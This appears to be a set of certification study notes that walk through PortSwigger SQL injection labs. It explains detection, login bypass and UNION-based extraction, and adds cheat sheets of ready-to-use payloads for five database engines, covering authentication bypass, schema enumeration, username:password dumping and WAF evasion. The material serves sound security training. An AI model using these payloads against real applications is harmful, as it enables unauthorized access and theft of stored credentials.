---
titulo: "BSCP - SQL Injection: explanation and walkthrough of all the Burp Suite labs"
tipo: apuntes
certificacion: BSCP
area: Web
fase: Exploitation
fecha: 2026-11-11
tags: [Injection, SQL Injection]
---

This post is a thorough, detailed review of SQL injection, a type of web vulnerability that lets an attacker inject into the query a web application uses to access its database. The impact varies, but it usually lets an attacker read the whole database and, in some cases, also modify and/or delete data. In many cases it also makes it possible to compromise the server and move laterally, and it can even cause a DoS (Denial of Service) on the server.

---

### How do you detect SQL injection?
There are automated tools and scanners that detect whether or not there is an SQL injection. To detect it manually, however, you have to understand how the web application communicates with the database, so that you can spot parameters that end up in database queries, try injecting "canaries" and observe how the application behaves. The typical "canaries" are the following:
- The (') character, to see whether errors or anomalies show up.
- SQL syntax that evaluates to the original value of the entry point and to a different value, to see whether the web application changes.
- Boolean conditions such as ``OR 1=1`` and ``OR 1=2``, looking for differences in the web application's responses.
- Payloads designed exclusively to cause delays when the SQL query runs, confirming that those delays happen in the web application.
- Out-of-band payloads

These are the most common ways to detect SQL injection, and they also match the types of SQL injection that exist (we will go into more detail as we go along).

### A simple example to understand the concept
Let's solve a simple example to understand exactly how an SQL injection vulnerability is exploited from start to finish. We will use the **SQL injection vulnerability in WHERE clause allowing retrieval of hidden data** lab from Burp Suite Academy.

The description says this lab contains an SQL injection vulnerability in the product category filter. This means the user can control the input passed to the server through the *category* parameter, and that the server isn't validating that value properly and is injecting it directly into the query that fetches the filtered products from the database. An example of legitimate use would be the following:

![Legitimate use of the application](../images/SQLI1.png)

The idea behind the exploitation is that we control the value inserted directly into the SQL query. In this case, the value of the *filter* parameter is injected into the query the database runs to get the products of a category:

```sql
SELECT * FROM products
WHERE category = 'USER_INPUT' AND released = 1
```

The goal of the lab is to show all the products, not just those that belong to a specific category and have *released = 1*.

To understand how to do it, we need to keep in mind how the *WHERE* clause is evaluated: the database goes through the rows one by one and checks whether the condition is met. For example, it compares the *category* field of each row with the value given in the *WHERE*; if they match, that comparison returns **TRUE**, and if not, **FALSE**. It also checks that *released = 1*. Each condition is evaluated atomically and then the **AND** operator is applied, so only the rows where both conditions are **TRUE** are returned.

As attackers, we can inject content into the query. So the question is: what condition would make the *WHERE* always return **TRUE**, regardless of the field values? The answer is to use the **OR** operator together with a condition that is always true. That way, even if the *category* comparison is false, **FALSE OR TRUE** returns **TRUE** and the row is selected.

An always-true condition can be, for example, **1=1**. For the injection to be valid, we have to preserve the query's syntax. Since we are injecting after a single quote, we first close the original string literal, add **OR 1=1** and comment out the rest of the query. A common payload would be:

```sql
' OR 1=1 -- -
``` 
The resulting query would look like this:
```sql
SELECT * FROM products
WHERE category = '' OR 1=1 -- -' AND released = 1
```

This way, **OR 1=1** makes the condition true for every row, and the `-- -` comment removes the rest of the original query, including **AND released = 1**. That is why all the products are returned, even those with *released = 0*.

It is important to note that commenting out the rest of the query is necessary if we want to get all the products. Without the comment, the query would be:

```sql
WHERE category = '' OR 1=1 AND released = 1
```

and, because of operator precedence, it would be interpreted as:

```sql
category = '' OR (1=1 AND released = 1)
```

So it wouldn't necessarily return all the products, only those with *released = 1*. By commenting out **AND released = 1**, we remove that restriction.

Finally, the comment syntax may vary depending on the database engine. In **MySQL**, `-- -` works because `--` requires a space after it; `#` can also be used. In other engines, `--` followed by a space is usually enough. If the payload is sent in the URL, spaces and quotes also have to be encoded properly.

Let's put the theory into practice with the lab:

1. Initial view of the web application, in this case a shop. It has a search box and a filter selector.

![Initial view of the web application](../images/SQLI2.png)

When a filter is selected, a GET request is made with the *filter* parameter and the category value in the URL, as follows:

```http
GET /filter?category=Gifts HTTP/1.1
```

2. We capture the request with Repeater to see exactly what is sent

![Request captured with Burp Suite](../images/SQLI3.png)

The response is the HTML generated on the server after looping through the products returned by the database. In the normal case, that set is filtered by the SQL query.

3. We try a canary to see whether there is a discrepancy between a legitimate request and a malicious one. In this case the canary will be ``'``.

![Request and response when a canary is injected](../images/SQLI4.png)

The server responds with a **500 Internal Server Error**. This indicates that an unhandled exception occurred in the backend. Specifically, the error comes from the database: when we inject a single quote as a canary, the query looks like this:

```sql
SELECT * FROM product WHERE category = ''' AND released = 1
```

The three quotes in a row break the syntax: the first opens the literal, the second closes it (empty string) and the third opens a literal that is never closed. The SQL engine can't parse the query and throws an error, and the backend, which doesn't handle it, returns a 500.

This behavior is a very useful signal for the attacker, because it confirms three things:

1. **User input is concatenated directly into the SQL query (there are no parameterized queries).**

2. **There is no error handling hiding the database failure.**

3. **We control the structure of the query, not just the value.**

The next step is to stop "breaking" the query and build a payload that closes the literal correctly and injects valid SQL, for example `' OR 1=1-- -`.

4. We inject that **payload**, in this case directly in the website's URL. It is important to URL-encode the payload.

![Simple SQL injection exploitation](../images/SQLI5.png)

We can see that the lab is solved, but more importantly, we get **ALL** the products in the database, regardless of category or any other field.

### Login bypass

The previous example explains in detail what SQL injection is and how to exploit it, and lets us really understand what is happening "behind the scenes" during the exploitation. Successfully exploiting SQL injection often comes down to understanding how the query is built, where the input is inserted and how we can control the query to cause a considerable impact.

In the second lab we will bypass the login, that is, we will log in as an **administrator** user without providing or validating the credentials. This is possible because there is an SQL injection in the username field: the username value is concatenated directly into the SQL query instead of using parameterized queries.

I would like to point out that in a pentest, in this case a web one, the difficulty lies mainly in identifying the possible vulnerabilities. Here we **know** the environment is vulnerable and we are biased towards a specific type of vulnerability. Real life is **NOT** like that, and I speak from experience: at first it is daunting, because you feel a bit lost. But experience, and the methodology you build with it, usually guides you quite well. That said, let's identify the vulnerable input. To do so, we use a canary in the username input of the ``/login`` endpoint.

![Request with a single quote in the username body parameter and Internal Server Error response](../images/SQLI6.png)

As the screenshot shows, the request sent is the following

```http
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

csrf=o7Qc6Nbo3RU3h8CP8XC9C5rFguXhjmBC&username=%27&password=test
```

It includes the anti-CSRF token, the username (the single quote URL-encoded as %27) and a test password. The server responds with a 500 Internal Server Error.

As in the previous lab, the error comes from the database: when we inject the quote, the query ends up with three quotes in a row ('''), the last of which opens a literal that is never closed. The SQL engine can't parse the query and throws an exception that the backend doesn't handle, returning a 500.

This result confirms two things: the user's input reaches the SQL query directly, and we control its structure.

How does the login work on the inside?

To understand the bypass, it helps to see which query runs when someone tries to log in. It would be equivalent to:

```sql
SELECT * FROM users WHERE username = 'USER_INPUT' AND password = 'PASSWORD_INPUT'
```

The backend takes the username and password from the form, concatenates them into the query and runs it. It then checks whether the query returned **at least one row** and, if so, considers the credentials valid and logs in as the user in that row. It doesn't validate the password again in code, since it fully trusts the query's result.

In this lab the goal is to log in as **administrator**, so the query we want to "force" is essentially:

```sql
SELECT * FROM users WHERE username = 'administrator' AND password = '...'
```

If we get that query to return the administrator's row without knowing their password, the backend will authenticate us as them. And that is where the injection comes in: since the username value is concatenated directly into the query, we can alter its structure so that the password check no longer matters.

A typical payload when we know the username to log in with is ``administrator'-- -``, which produces the following query:

```sql
SELECT * FROM USERS WHERE username = 'administrator'-- - AND password = 'test'
``` 

The `-- -` comments out the rest of the query, including the password check. The query returns the administrator's row and the backend authenticates us as them. So we try that payload:

![Request and response of the successful bypass, with a redirect](../images/SQLI7.png)

We confirm the redirect and the exploitation of the vulnerability:

![SQL injection confirmed: login bypassed as the administrator user](../images/SQLI8.png)

### Cheat sheet: identifying the database engine

Each database engine speaks a different SQL dialect. Comment syntax, concatenation operators, version functions, metadata tables and even whether the `FROM` clause is mandatory change from one engine to another. That is why identifying the engine **isn't an optional step**: a payload that works on MySQL can fail miserably on Oracle or SQL Server, and without knowing what we are talking to we will waste time trying incompatible syntax.

This section covers the key differences and the minimal payloads to identify the five most common engines in web environments: **MySQL/MariaDB, PostgreSQL, Microsoft SQL Server (MSSQL), Oracle and SQLite**.

#### Comparison table of key constructs

| Construct | MySQL / MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **Version function** | `@@version` or `version()` | `version()` | `@@version` | `SELECT banner FROM v$version` | `sqlite_version()` |
| **String concatenation** | `CONCAT('a','b')` or `'a' 'b'` | `'a' \|\| 'b'` | `'a' + 'b'` or `CONCAT()` | `'a' \|\| 'b'` or `CONCAT()` | `'a' \|\| 'b'` |
| **Line comment** | `-- ` (space required) or `#` | `-- ` | `-- ` | `-- ` | `-- ` |
| **Block comment** | `/* */` and `/*! */` | `/* */` (nestable) | `/* */` | `/* */` | `/* */` |
| **Constant `SELECT`** | No `FROM` needed | No `FROM` needed | No `FROM` needed | **`FROM DUAL` required** | No `FROM` needed |
| **Row limit** | `LIMIT n OFFSET m` | `LIMIT n OFFSET m` | `SELECT TOP n` | `WHERE rownum <= n` | `LIMIT n OFFSET m` |

> **Note on `||` in MySQL**: the `||` operator means **logical OR** by default (unless `PIPES_AS_CONCAT` is enabled). That is why MySQL doesn't use `||` to concatenate and relies on `CONCAT()` or on placing strings side by side with a space.

#### Clues in the error messages

When database errors reach the client, the message itself usually gives the engine away. These are the most characteristic fragments:

| Fragment in the error | Likely engine |
| :--- | :--- |
| `You have an error in your SQL syntax` / `check the manual that corresponds to your MySQL server version` | **MySQL / MariaDB** |
| `pg_query()`, `PSQLException`, `LINE n:` | **PostgreSQL** |
| `Microsoft SQL Server`, `Unclosed quotation mark after the character string`, `Incorrect syntax near` | **MSSQL** |
| `ORA-` followed by a five-digit code, `Oracle error` | **Oracle** |
| `SQLite` (on its own, or generic syntax messages with no server prefix) | **SQLite** |

#### Identification by engine: payloads and quirks

Below, for each engine, is how to read the version, how to try a minimal `UNION SELECT` and which delay functions to use if the identification is blind (*time-based*).

##### MySQL / MariaDB

- **Version**: `SELECT @@version` or `SELECT version()`. The typical result is a string such as `8.0.35-0ubuntu0.22.04.1` or `10.6.12-MariaDB`.
- **Comments**: `-- ` **requires a space** after the two hyphens; `#` also works. In contexts where spaces are filtered, `/**/` can act as a separator.
- **`UNION SELECT` test** (assuming 2 columns): `' UNION SELECT @@version, NULL-- -`.
- **Time-based**: `' AND SLEEP(5)-- -` or `' AND IF(1=1, SLEEP(5), 0)-- -`.
- **Schema**: `information_schema.tables` and `information_schema.columns`.

##### PostgreSQL

- **Version**: `SELECT version()`. It returns a string such as `PostgreSQL 16.2 on x86_64-pc-linux-gnu...`.
- **Concatenation**: `'a' || 'b'`. The `||` operator is exclusively for concatenation, unlike in MySQL.
- **`UNION SELECT` test**: `' UNION SELECT version(), NULL-- -`.
- **Time-based**: `' AND pg_sleep(5)-- -` or `' AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -`.
- **Schema**: `information_schema.tables` (often filtering by `table_schema = 'public'`).

##### Microsoft SQL Server (MSSQL)

- **Version**: `SELECT @@version`. It returns a string starting with `Microsoft SQL Server ...`.
- **Concatenation**: `'a' + 'b'`. The `+` operator is both addition and concatenation; with numeric types, it adds.
- **`UNION SELECT` test**: `' UNION SELECT @@version, NULL-- ` (in MSSQL the `--` comment doesn't require a space after it, although adding one is good practice).
- **Time-based**: `'; WAITFOR DELAY '0:0:5'-- ` or `' IF (1=1) WAITFOR DELAY '0:0:5'-- `.
- **Schema**: `sysobjects` (system tables) or `information_schema` in modern versions.

##### Oracle

- **Version**: `SELECT banner FROM v$version`. It returns several rows; the first one usually contains the engine version (e.g. `Oracle Database 19c...`). It can be limited with `WHERE rownum = 1`.
- **Key restriction**: **every `SELECT` must have a `FROM`**. For constant values, the dummy table `DUAL` is used. This is the quirk that gave the engine away in this lab.
- **Comment**: `-- ` (with a space after it).
- **`UNION SELECT` test**: `' UNION SELECT banner, NULL FROM v$version-- -`. If the number of columns doesn't match, adjust the `NULL`s.
- **Time-based**: `' AND dbms_pipe.receive_message('a', 5)-- -` (or `dbms_lock.sleep(5)` in more recent versions).
- **Schema**: `all_tables`, `all_tab_columns`, `user_tables`, `user_tab_columns`.

##### SQLite

- **Version**: `SELECT sqlite_version()`. It returns a string such as `3.45.1`.
- **Concatenation**: `'a' || 'b'`.
- **Comment**: `-- ` (with a space after it).
- **`UNION SELECT` test**: `' UNION SELECT sqlite_version(), NULL-- -` (no `FROM` needed).
- **Time-based**: SQLite **has no native delay function** like `SLEEP`. Blind tests rely on heavy queries (e.g. `RANDOMBLOB(100000000)`), which makes it less suitable for time-based techniques.
- **Schema**: `sqlite_master` (contains the schema of tables and indexes).

#### Practical identification procedure

Identification goes in order of increasing cost: first we use the information we already have, then we trigger errors and, if necessary, we use syntax or time differentials.

1. **Inference from context**: an `.aspx` endpoint behind IIS suggests MSSQL; a WordPress or Laravel application suggests MySQL/MariaDB; Django or Rails suggests PostgreSQL. It is an initial clue, not a confirmation.
2. **Reading errors**: if any database error reaches the client, the table in "Clues in the error messages" is usually enough to identify the engine.
3. **Syntax differentials**: if errors are suppressed, we send a payload that is only valid on one engine and watch whether the response changes (for example, a `UNION SELECT` with and without `FROM`). This works even in blind mode, using the boolean oracle.
4. **Version functions**: once the engine is identified, we read the exact version string to know which features (aggregate functions, JSON, etc.) are available.

With this guide, engine identification is covered systematically, so we can move on to the next lab.

### Exfiltrating the type and version of an Oracle database through UNION SQL injection

In the previous scenarios we managed to show hidden information and bypass a web portal's authentication as administrator. Both are considerable impacts. However, if we can inject into the query, we can escalate the impact by directly reading variables and tables from the database, which also changes the scope from a web application to the database.

In this lab we will do exactly that: read the database type and its version from the information the database itself exposes.

1. We start by applying the methodology of testing every user-controllable input. In this case, clicking on a category makes a GET request with that category's value in the parameter, as the request shows.

```http
GET /filter?category=Pets HTTP/1.1
```

So we try a canary (in this case a single quote) in the `category` parameter and get the following response:

![Request with a URL-encoded single quote and internal server error response](../images/SQLI9.png)

As in the previous cases, we get an internal server error caused by the **SQL syntax error**: the backend doesn't handle errors, so the exception propagates and the server returns a 500.

Having identified the vulnerable input and seen an anomalous response compared with the expected behavior, we consider the category parameter a candidate for SQL injection. To confirm it, we send a harmless payload that doesn't extract sensitive information but simply alters the query's logic. For that, we need to understand how the query runs, where we are injecting and what impact we want to cause. The query is something like:

```sql
SELECT * FROM object WHERE category = 'CATEGORY_INPUT'
```

To confirm the finding, we can inject two payloads: one that makes the condition always **TRUE** (returning all the objects) and another that makes it always **FALSE** (returning none). If the responses differ, the injection is confirmed.

- **TRUE** *payload*:

```sql
SELECT * FROM object WHERE category = '' OR 1=1-- -
```

So the **payload** is `' OR 1=1-- -`

- **FALSE** *payload*:

```sql
SELECT * FROM object WHERE category = '' OR 1=2-- -
```

As a more robust alternative, `' AND 1=2-- -` guarantees that the condition is false even if there are rows with category = ''.

The responses **CONFIRM** the vulnerability:

![Response with objects returned by the TRUE payload](../images/SQLI10.png)

![Response with no objects returned by the FALSE payload](../images/SQLI11.png)

Since the **TRUE** and **FALSE** *payloads* give different responses, we confirm that the vulnerability exists and move on to exploiting it systematically. The first step is to determine how many columns the query selects. This can be done in several ways, one of them being the ORDER BY clause:

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
' ORDER BY 3-- -
```

We increase the number until the application returns an error or changes its behavior, which means we have gone past the number of columns in the SELECT. The last value that works gives us the number of columns. With that information, the next step is to use UNION SELECT with NULL in each position to identify which columns accept text and are reflected in the response, and from there extract the information we want (database type and version).

In this case, we try `' ORDER BY 1-- -` and `' ORDER BY 2-- -` and get a correct response. However, `' ORDER BY 3-- -` returns an internal server error, which suggests that the query has two fields.

![Checking the number of columns selected by the query](../images/SQLI12.png)

With the `' ORDER BY 2-- -` *payload* we get no error, which means the query selects at least two columns.

![Error when trying to order by the third column](../images/SQLI13.png)

However, with the `' ORDER BY 3-- -` *payload* we get an internal server error: the engine returns an error because position 3 doesn't exist in the **SELECT**. Note that this isn't a syntax error: the query is syntactically valid but references a nonexistent column *(Unknown column '3' in 'order clause' in MySQL)*. The **backend**, which doesn't handle the exception, returns a 500. Combining both tests, we conclude that the query selects exactly two columns.

The next step is to check whether any of those columns accepts text and is reflected in the response, so we can exfiltrate information through it. For this we use **UNION SELECT**, which requires the second query to have the same number of columns as the original (two, in this case). We keep one column as NULL to isolate the test in the other:

```sql
' UNION SELECT 'a', NULL-- -
' UNION SELECT NULL, 'a'-- -
```

If the engine accepts the UNION and the value 'a' appears in the web interface, that column accepts text and is reflected in the response, which makes it the candidate for exfiltrating data. With that information we can build the final payload to read the database type and version.

However, this payload returns a 500 Internal Server Error:

![Internal server error despite the payload being correct](../images/SQLI14.png)

This failure is valuable information. The query is syntactically correct in most engines (**MySQL**, **PostgreSQL**, **SQL Server** and **SQLite** allow a *SELECT* of constant expressions without *FROM*), so the error points to an engine with an additional restriction. That engine is **Oracle**, where every *SELECT* must have a *FROM* clause, even when only constant values are selected. For those cases **Oracle** provides the special table **DUAL**, a dummy table with one row and one column meant precisely for this kind of query.

Adding `FROM DUAL`, the *payload* becomes:

```sql
' UNION SELECT 'a', NULL FROM DUAL-- -
```

This time the query runs correctly and the value 'a' is reflected in the web interface:

![Oracle engine and data exfiltration channel confirmed](../images/SQLI15.png)

This result gives us two conclusions at once:

The engine is Oracle, because the query only works when FROM DUAL is added. It is a characteristic behavior that is hard to confuse with other engines.

The first column accepts text and is reflected in the response, so it is the candidate for exfiltrating data.

This particular lab asks us to get the banner with the database version. Knowing the engine is Oracle, the payload to read it is the following:

```sql
' UNION SELECT banner, NULL FROM v$version-- -
```

This confirms the exfiltration of the database type and version, which was the goal of the lab:

![Valid injection exfiltrating the database version](../images/SQLI16.png)

### Exfiltrating the type and version of a MySQL and Microsoft database through UNION SQL injection

The next lab is very similar to the previous one, but now we are facing a MySQL database engine.

So we follow the methodology:

1. We enter a single quote to see whether the server behaves differently.

![Single quote causing an internal server error](../images/SQLI17.png)

2. We confirm the SQL injection with the TRUE and FALSE payloads

![Always-TRUE payload returning data](../images/SQLI18.png)

![Always-FALSE payload returning no data](../images/SQLI19.png)

3. We reflect 'a' to see which fields we can write to with the **UNION** clause

![Payload reflecting a field that can be written to](../images/SQLI20.png)

We confirm which field can be written to, and also that the database isn't Oracle, because there is no need to add **FROM DUAL**.

4. We try to exfiltrate the database type and version with `version()`

![Database version successfully exfiltrated](../images/SQLI21.png)

### Cheat sheet: full enumeration via UNION SQL injection

Once the injection is confirmed and the number of columns is known, `UNION SELECT` lets us **append a second query** whose results are shown together with those of the original one. The enumeration flow is always the same:

1. **Basic information**: version, current user, current database.
2. **Schemas / databases**: list the available containers.
3. **Tables**: list the tables in the schema or database of interest.
4. **Columns**: list the columns of the target table.
5. **Data**: extract the values of the columns of interest.

Each step is detailed below for each engine. The payloads assume that the original query has **N columns** and that the **first column is text** and is reflected in the response; adjust the `NULL`s and the position of the data as needed.

#### Summary table: string aggregation functions

When a query returns several rows and there is only one column to show results in, you need a function that **concatenates several rows into a single string**:

| Engine | Aggregate function | Example |
| :--- | :--- | :--- |
| **MySQL / MariaDB** | `GROUP_CONCAT()` | `GROUP_CONCAT(table_name)` |
| **PostgreSQL** | `STRING_AGG()` | `STRING_AGG(table_name, ',')` |
| **MSSQL** | `STRING_AGG()` (2017+) or `FOR XML PATH` | `STRING_AGG(name, ',')` |
| **Oracle** | `LISTAGG()` (11g+) | `LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name)` |
| **SQLite** | `GROUP_CONCAT()` | `GROUP_CONCAT(tbl_name)` |

---

#### MySQL / MariaDB

##### Basic information

```sql
' UNION SELECT @@version, NULL-- -
' UNION SELECT user(), NULL-- -
' UNION SELECT database(), NULL-- -
```

##### Schemas / databases

```sql
' UNION SELECT schema_name, NULL FROM information_schema.schemata-- -
' UNION SELECT GROUP_CONCAT(schema_name), NULL FROM information_schema.schemata-- -
```

##### Tables

```sql
-- Tables in the current database
' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = database()-- -

-- All tables (all databases)
' UNION SELECT GROUP_CONCAT(table_name), NULL FROM information_schema.tables-- -

-- Tables in a specific database
' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = 'DB_NAME'-- -
```

##### Columns

```sql
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users'-- -

' UNION SELECT GROUP_CONCAT(column_name), NULL FROM information_schema.columns WHERE table_name = 'users'-- -
```

##### Data extraction

```sql
-- One row
' UNION SELECT username, password FROM users LIMIT 1-- -

-- Multiple rows in a single cell
' UNION SELECT GROUP_CONCAT(username, 0x3a, password), NULL FROM users-- -

-- Concatenation with CONCAT()
' UNION SELECT CONCAT(username, ':', password), NULL FROM users-- -
```

---

#### PostgreSQL

##### Basic information

```sql
' UNION SELECT version(), NULL-- -
' UNION SELECT current_user, NULL-- -
' UNION SELECT current_database(), NULL-- -
```

##### Schemas / databases

```sql
' UNION SELECT datname, NULL FROM pg_database-- -
' UNION SELECT STRING_AGG(datname, ','), NULL FROM pg_database-- -
```

##### Tables

```sql
-- 'public' schema (the usual one)
' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema = 'public'-- -

-- Alternative with pg_tables
' UNION SELECT tablename, NULL FROM pg_tables WHERE schemaname = 'public'-- -

-- All tables in a single cell
' UNION SELECT STRING_AGG(table_name, ','), NULL FROM information_schema.tables WHERE table_schema = 'public'-- -
```

##### Columns

```sql
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users'-- -

' UNION SELECT STRING_AGG(column_name, ','), NULL FROM information_schema.columns WHERE table_name = 'users'-- -
```

##### Data extraction

```sql
-- One row
' UNION SELECT username, password FROM users LIMIT 1-- -

-- Multiple rows (concatenation with || and STRING_AGG)
' UNION SELECT STRING_AGG(username || ':' || password, ','), NULL FROM users-- -
```

---

#### Microsoft SQL Server (MSSQL)

##### Basic information

```sql
' UNION SELECT @@version, NULL-- -
' UNION SELECT DB_NAME(), NULL-- -
' UNION SELECT SYSTEM_USER, NULL-- -
```

##### Databases

```sql
' UNION SELECT name, NULL FROM master..sysdatabases-- -
' UNION SELECT STRING_AGG(name, ','), NULL FROM master..sysdatabases-- -
```

##### Tables

```sql
-- User tables in the current database
' UNION SELECT name, NULL FROM sysobjects WHERE xtype = 'U'-- -

-- Tables in another database
' UNION SELECT name, NULL FROM DB_NAME..sysobjects WHERE xtype = 'U'-- -

-- Alternative with information_schema
' UNION SELECT table_name, NULL FROM information_schema.tables-- -
```

##### Columns

```sql
-- Columns by table name
' UNION SELECT name, NULL FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = 'users')-- -

-- Alternative with information_schema
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users'-- -
```

##### Data extraction

```sql
-- One row
' UNION SELECT TOP 1 username, password FROM users-- -

-- Multiple rows with STRING_AGG (2017+)
' UNION SELECT STRING_AGG(username + ':' + password, ','), NULL FROM users-- -

-- Multiple rows with FOR XML PATH (any version)
' UNION SELECT (SELECT username + ':' + password + ',' FROM users FOR XML PATH('')), NULL-- -
```

---

#### Oracle

> **Reminder**: in Oracle **every `SELECT` requires `FROM`**. For constant values, use `FROM DUAL`.

##### Basic information

```sql
' UNION SELECT banner, NULL FROM v$version-- -
' UNION SELECT user, NULL FROM DUAL-- -
' UNION SELECT global_name, NULL FROM global_name-- -
```

##### Schemas / owners

```sql
' UNION SELECT DISTINCT owner, NULL FROM all_tables-- -
' UNION SELECT LISTAGG(owner, ',') WITHIN GROUP (ORDER BY owner), NULL FROM (SELECT DISTINCT owner FROM all_tables)-- -
```

##### Tables

```sql
' UNION SELECT table_name, NULL FROM all_tables-- -
' UNION SELECT owner || '.' || table_name, NULL FROM all_tables-- -
' UNION SELECT LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name), NULL FROM all_tables-- -
```

##### Columns

```sql
' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name = 'USERS'-- -
' UNION SELECT column_name, data_type FROM all_tab_columns WHERE table_name = 'USERS'-- -
' UNION SELECT LISTAGG(column_name, ',') WITHIN GROUP (ORDER BY column_name), NULL FROM all_tab_columns WHERE table_name = 'USERS'-- -
```

##### Data extraction

```sql
-- One row (mind the rownum)
' UNION SELECT username, password FROM users WHERE rownum = 1-- -

-- Concatenation with ||
' UNION SELECT username || ':' || password, NULL FROM users WHERE rownum = 1-- -

-- Multiple rows with LISTAGG (11g+)
' UNION SELECT LISTAGG(username || ':' || password, ',') WITHIN GROUP (ORDER BY username), NULL FROM users-- -
```

---

#### SQLite

##### Basic information

```sql
' UNION SELECT sqlite_version(), NULL-- -
' UNION SELECT sql, NULL FROM sqlite_master WHERE type = 'table'-- -
```

##### Full schema

SQLite **has no `information_schema`**. All the metadata (tables, indexes, views, triggers) lives in `sqlite_master` (or `sqlite_schema`), and its `sql` column stores the original `CREATE` statement. A single query can reveal the whole structure:

```sql
-- Full schema (all the CREATE statements)
' UNION SELECT sql, NULL FROM sqlite_master-- -

-- Tables only (excluding SQLite's internal ones)
' UNION SELECT sql, NULL FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'-- -
```

##### Tables

```sql
' UNION SELECT name, NULL FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'-- -
' UNION SELECT GROUP_CONCAT(name), NULL FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'-- -
```

##### Columns

```sql
-- From the stored CREATE statement
' UNION SELECT sql, NULL FROM sqlite_master WHERE type = 'table' AND name = 'users'-- -

-- With pragma_table_info (SQLite 3.16+)
' UNION SELECT GROUP_CONCAT(name), NULL FROM pragma_table_info('users')-- -
```

##### Data extraction

```sql
-- One row
' UNION SELECT username, password FROM users LIMIT 1-- -

-- Multiple rows
' UNION SELECT GROUP_CONCAT(username || ':' || password), NULL FROM users-- -
```

---

#### General notes

- **Adjusting columns**: all the payloads assume a text column in the first position. If the reflected column is a different one, move the data to that position and fill the rest with `NULL`.
- **Quotes and comments**: the `-- -` comment style works in most engines, but in MySQL you can also use `#`. In MSSQL the comment can be `--` with no extra space.
- **Row limit**: when the application only shows the first row, use `LIMIT 1` (MySQL, PostgreSQL, SQLite), `TOP 1` (MSSQL) or `WHERE rownum = 1` (Oracle) to control which row is returned.
- **Encoding**: in real environments, payloads must be URL-encoded (spaces as `%20`, quotes as `%27`, etc.) if they are sent in the URL.
- **WAF**: if there is a web application firewall, you may need bypasses with inline comments (`/*!UNION*/`, `UN/**/ION`), case changes or alternative encodings.

### Exfiltrating the contents (databases, tables, columns, data) of a non-Oracle database

In the next lab we will exfiltrate information from the database. The main goal is to log in as the **administrator** user.

![Possible SQL injection: a canary causes an internal server error](../images/SQLI22.png)

![Always-true payload returning objects in the response](../images/SQLI23.png)

![Always-false payload returning NO objects in the response](../images/SQLI24.png)

![Payload to find a field where the information is reflected](../images/SQLI25.png)

![Payload to discover the database engine and version](../images/SQLI26.png)

![Payload to get the database tables](../image.png)